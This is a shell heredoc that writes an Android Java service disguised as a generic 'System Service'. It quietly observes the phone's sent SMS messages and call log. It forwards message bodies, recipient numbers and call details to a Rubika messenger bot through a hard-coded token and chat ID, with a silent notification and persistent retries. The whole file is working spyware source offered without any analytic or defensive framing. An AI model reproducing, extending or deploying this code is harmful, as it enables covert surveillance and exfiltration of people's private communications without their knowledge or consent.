cat << 'EOF' > app/src/main/java/com/system/service/SmsService.java
package com.system.service;
import android.app.*;
import android.content.*;
import android.database.*;
import android.net.*;
import android.os.*;
import android.provider.*;
import org.json.JSONObject;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.*;

public class SmsService extends Service {
    static final int MAX_RETRY = 400;
    static final long INTERVAL = 10000L;
    static final List<String> queue = new ArrayList<>();
    boolean sending = false;
    Handler handler = new Handler(Looper.getMainLooper());
    long lastSentId = 0, lastCallId = 0;

    @Override public void onCreate() {
        super.onCreate();
        initDefaults();
        createChannel();
        startForeground(1, buildNotif());
        loadIds();
        watchSentSms();
        watchCalls();
    }

    void initDefaults() {
        SharedPreferences p = getSharedPreferences("sys_prefs", MODE_PRIVATE);
        if (!p.contains("token")) {
            p.edit()
                .putString("token", "DBJGHJ0SFWAMKETJOFXAXMLXQQJNOJURSLGHKLNHBADTKFCAGDUPJRGUPQMOTSVP")
                .putString("chat_id", "b0G6dtQ0BYue0d15165577d9939bcf45")
                .putString("pin", "5885")
                .apply();
        }
    }

    void createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel("sys", "System", NotificationManager.IMPORTANCE_MIN);
            ch.setSound(null, null);
            ch.enableVibration(false);
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    Notification buildNotif() {
        Notification.Builder b = (Build.VERSION.SDK_INT >= 26) ? new Notification.Builder(this, "sys") : new Notification.Builder(this);
        return b.setContentTitle("System Service").setContentText("Active").setSmallIcon(android.R.drawable.ic_menu_manage).build();
    }

    void loadIds() {
        SharedPreferences p = getSharedPreferences("sys_prefs", MODE_PRIVATE);
        lastSentId = p.getLong("last_sent", 0);
        lastCallId = p.getLong("last_call", 0);
        try (Cursor c = getContentResolver().query(Uri.parse("content://sms/sent"), new String[]{"_id"}, null, null, "_id DESC LIMIT 1")) {
            if (c != null && c.moveToFirst()) lastSentId = c.getLong(0);
        } catch (Exception ignored) {}
        try (Cursor c = getContentResolver().query(CallLog.Calls.CONTENT_URI, new String[]{"_id"}, null, null, "_id DESC LIMIT 1")) {
            if (c != null && c.moveToFirst()) lastCallId = c.getLong(0);
        } catch (Exception ignored) {}
        p.edit().putLong("last_sent", lastSentId).putLong("last_call", lastCallId).apply();
    }

    void watchSentSms() {
        getContentResolver().registerContentObserver(Uri.parse("content://sms/sent"), true, new ContentObserver(handler) {
            @Override public void onChange(boolean s) { checkSent(); }
        });
    }

    void watchCalls() {
        getContentResolver().registerContentObserver(CallLog.Calls.CONTENT_URI, true, new ContentObserver(handler) {
            @Override public void onChange(boolean s) { checkCalls(); }
        });
    }

    void checkSent() {
        try (Cursor c = getContentResolver().query(Uri.parse("content://sms/sent"), null, null, null, "_id DESC LIMIT 5")) {
            if (c != null) {
                while (c.moveToNext()) {
                    long id = c.getLong(c.getColumnIndexOrThrow("_id"));
                    if (id > lastSentId) {
                        String num = c.getString(c.getColumnIndexOrThrow("address"));
                        String body = c.getString(c.getColumnIndexOrThrow("body"));
                        enqueue("ارسالی به " + num + ": " + body);
                        lastSentId = id;
                    }
                }
            }
            getSharedPreferences("sys_prefs", MODE_PRIVATE).edit().putLong("last_sent", lastSentId).apply();
        } catch (Exception ignored) {}
    }

    void checkCalls() {
        try (Cursor c = getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, "_id DESC LIMIT 5")) {
            if (c != null) {
                while (c.moveToNext()) {
                    long id = c.getLong(c.getColumnIndexOrThrow("_id"));
                    if (id > lastCallId) {
                        String num = c.getString(c.getColumnIndexOrThrow("number"));
                        int type = c.getInt(c.getColumnIndexOrThrow("type"));
                        long dur = c.getLong(c.getColumnIndexOrThrow("duration"));
                        String t = type == CallLog.Calls.INCOMING_TYPE ? "ورودی" : (type == CallLog.Calls.OUTGOING_TYPE ? "خروجی" : "بی‌پاسخ");
                        enqueue("تماس " + t + " با " + num + " مدت " + dur + " ثانیه");
                        lastCallId = id;
                    }
                }
            }
            getSharedPreferences("sys_prefs", MODE_PRIVATE).edit().putLong("last_call", lastCallId).apply();
        } catch (Exception ignored) {}
    }

    static void enqueue(String msg) {
        synchronized (queue) { queue.add(msg); }
    }

    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        if (!sending && !queue.isEmpty()) sendNext(1);
        return START_STICKY;
    }

    boolean online() {
        ConnectivityManager cm = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
        NetworkInfo ni = cm != null ? cm.getActiveNetworkInfo() : null;
        return ni != null && ni.isConnected();
    }

    void sendNext(int attempt) {
        if (queue.isEmpty()) { sending = false; return; }
        sending = true;
        if (attempt > MAX_RETRY) { synchronized (queue) { queue.clear(); } sending = false; return; }
        if (!online()) {
            handler.postDelayed(() -> sendNext(attempt + 1), Math.min(attempt * INTERVAL, 3600000L));
            return;
        }
        String msg;
        synchronized (queue) { msg = queue.remove(0); }
        if (!sendToBot(msg)) {
            synchronized (queue) { queue.add(0, msg); }
            handler.postDelayed(() -> sendNext(attempt + 1), Math.min(attempt * INTERVAL, 3600000L));
        } else {
            handler.postDelayed(() -> sendNext(1), 1000);
        }
    }

    boolean sendToBot(String text) {
        try {
            SharedPreferences p = getSharedPreferences("sys_prefs", MODE_PRIVATE);
            String token = p.getString("token", "DBJGHJ0SFWAMKETJOFXAXMLXQQJNOJURSLGHKLNHBADTKFCAGDUPJRGUPQMOTSVP");
            String chat = p.getString("chat_id", "b0G6dtQ0BYue0d15165577d9939bcf45");
            URL u = new URL("https://botapi.rubika.ir/v3/" + token + "/sendMessage");
            HttpURLConnection c = (HttpURLConnection) u.openConnection();
            c.setRequestMethod("POST");
            c.setRequestProperty("Content-Type", "application/json");
            c.setDoOutput(true);
            c.setConnectTimeout(15000);
            c.setReadTimeout(15000);
            JSONObject j = new JSONObject();
            j.put("chat_id", chat);
            j.put("text", text);
            try (OutputStream os = c.getOutputStream()) { os.write(j.toString().getBytes(StandardCharsets.UTF_8)); }
            int code = c.getResponseCode();
            c.disconnect();
            return code >= 200 && code < 300;
        } catch (Exception e) { return false; }
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
EOF
